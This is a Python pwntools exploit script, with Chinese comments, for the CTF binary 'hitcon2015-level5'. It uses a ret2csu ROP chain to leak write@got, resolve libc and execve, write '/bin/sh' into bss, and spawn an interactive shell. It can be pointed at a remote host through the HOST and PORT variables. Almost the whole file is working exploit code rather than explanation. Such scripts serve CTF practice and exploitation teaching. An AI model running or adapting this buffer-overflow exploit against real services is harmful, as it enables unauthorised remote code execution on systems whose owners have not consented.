#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
hitcon2015-level5  ret2csu 

三阶段：
  1) write(1, write@got, 8)            泄露 write 运行地址 -> 反解 libc 基址 -> 得到 execve 真实地址
  2) read(0, bss, 16)                  把 [execve 真实地址 + "/bin/sh"] 写进 bss
  3) execve(bss+8, 0, 0)               r12 指向 bss

  A. 程序启动与每次回到 main 都会先输出 "Hello, World\\n"
  B. 本题 csu_front 的映射是 rdx<-r13、rsi<-r14、edi<-r15

用法：
    python3 level5_ret2csu_exp.py                         # 本地，自动用系统 libc
    LIBC=/path/to/libc.so.6 python3 level5_ret2csu_exp.py  # 指定与靶机一致的 libc
    TARGET=/path/to/level5 python3 level5_ret2csu_exp.py
"""
import os
import sys
import time
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

BIN = os.environ.get('TARGET', './level5')
HOST = os.environ.get('HOST')
PORT = os.environ.get('PORT')
LIBC_PATH = os.environ.get('LIBC')

elf = ELF(BIN, checksec=False)
context.binary = elf

# ---- 本题固定地址（No PIE，可直接写常量） ----
CSU_END = 0x40061A        # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_FRONT = 0x400600      # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]; ...
MAIN = elf.symbols['main']              # 0x400587
WRITE_GOT = elf.got['write']            # 0x601018
READ_GOT = elf.got['read']              # 0x601020
BSS = elf.bss() + 0x800                 # 0x601840，仍在本进程可写页内

OFFSET = 0x88             # buf(0x80) + saved rbp(8)
GREET = b'Hello, World\n'


def check_gadget():
    if elf.read(CSU_FRONT, 2) != b'\x4c\x89' or elf.read(CSU_END, 1) != b'\x5b':
        log.warning('csu 地址与预期字节不符，请用 ROPgadget 复核：')
        log.warning('  ROPgadget --binary %s | grep "pop rbx"' % BIN)


def csu(r12, rdx, rsi, rdi, tail):
    payload = b'A' * OFFSET
    payload += p64(CSU_END)
    payload += p64(0) + p64(1)              # rbx=0, rbp=1，保证 cmp 后顺序走完
    payload += p64(r12) + p64(rdx) + p64(rsi) + p64(rdi)
    payload += p64(CSU_FRONT)
    payload += p64(0) * 7                   # add rsp,8 跳过 1 槽 + 6 次 pop 的占位
    payload += b''.join(p64(x) for x in tail)
    return payload


def start():
    if HOST:
        return remote(HOST, int(PORT))
    if not os.path.exists(BIN):
        log.failure('找不到 %s，请放到当前目录或用 TARGET= 指定' % BIN)
        sys.exit(1)
    if not os.access(BIN, os.X_OK):
        os.chmod(BIN, 0o755)
    return process(BIN)


def resolve_libc(write_addr):
    path = LIBC_PATH
    if not path:
        for cand in ('/lib/x86_64-linux-gnu/libc.so.6', '/usr/lib/x86_64-linux-gnu/libc.so.6'):
            if os.path.exists(cand):
                path = cand
                break
    if path:
        libc = ELF(path, checksec=False)
        log.info('使用 libc：%s' % path)
        base = write_addr - libc.symbols['write']
        return base, base + libc.symbols['execve']
    from LibcSearcher import LibcSearcher
    obj = LibcSearcher('write', write_addr)
    base = write_addr - obj.dump('write')
    return base, base + obj.dump('execve')


def main():
    check_gadget()
    io = start()
    log.info('main=%#x write_got=%#x read_got=%#x bss=%#x' % (MAIN, WRITE_GOT, READ_GOT, BSS))

    # 阶段一：泄露 write 运行地址，回到 main
    io.recvuntil(GREET, timeout=3)
    io.send(csu(WRITE_GOT, 8, WRITE_GOT, 1, [MAIN]))
    leak = u64(io.recvn(8, timeout=3))
    if not (0x700000000000 <= leak < 0x800000000000):
        log.failure('泄露值异常（可能忽略了问候语）：%#x' % leak)
        io.close()
        sys.exit(1)
    log.success('write 运行地址 = %#x' % leak)

    base, execve_addr = resolve_libc(leak)
    log.success('libc 基址 = %#x' % base)
    log.success('execve    = %#x' % execve_addr)

    # 阶段二：把 execve 地址与 /bin/sh 一起写进 bss
    io.recvuntil(GREET, timeout=3)
    io.send(csu(READ_GOT, 0x10, BSS, 0, [MAIN]))
    time.sleep(0.2)
    io.send(p64(execve_addr) + b'/bin/sh\x00')

    # 阶段三：execve(bss+8, 0, 0)，r12 指向 bss（里面存的是 execve 地址）
    io.recvuntil(GREET, timeout=3)
    io.send(csu(BSS, 0, 0, BSS + 8, [0]))

    io.interactive()


if __name__ == '__main__':
    main()
